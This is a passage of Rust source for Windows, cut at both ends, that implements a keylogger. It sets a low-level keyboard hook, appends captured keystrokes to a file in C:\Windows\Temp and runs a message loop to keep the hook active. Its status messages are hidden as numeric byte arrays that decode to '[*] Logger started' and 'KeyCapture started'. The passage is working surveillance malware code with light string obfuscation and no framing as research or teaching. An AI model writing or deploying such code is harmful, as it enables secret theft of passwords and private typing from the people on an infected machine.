    CallNextHookEx(k0, nc, wp, lp)
}

fn l1(cnt: &str) {
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open("C:\\Windows\\Temp\\log.txt") {
        let _ = writeln!(f, "{}", cnt);
    }
}

unsafe fn u1() {
    UnhookWindowsHookEx(k0);
}

fn main() {
    unsafe {
        let msg1 = [91,42,93,32,76,111,103,103,101,114,32,115,116,97,114,116,101,100];
        println!("{}", b2s(&msg1));
        let h = GetModuleHandleW(null_mut());
        if h.is_null() {
            let m = [70,97,105,108,101,100,32,116,111,32,103,101,116,32,109,111,100,117,108,101,32,104,97,110,100,108,101];
            println!("{}", b2s(&m));
            return;
        }
        k0 = SetWindowsHookExW(WH_KEYBOARD_LL, Some(h1), h, 0);
        if k0.is_null() {
            let m2 = [70,97,105,108,101,100,32,116,111,32,115,101,116,32,104,111,111,107];
            println!("{}", b2s(&m2));
            return;
        }
        let msg2 = [91,42,93,32,75,101,121,67,97,112,116,117,114,101,32,115,116,97,114,116,101,100,32,104,97,110,100,108,101,114,32,115,101,116];
        println!("{}", b2s(&msg2));

        // Message loop to keep the hook alive
        let mut msg: MSG = std::mem::zeroed();
        while GetMessageW(&mut msg, null_mut(), 0, 0) != 0 {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        u1();
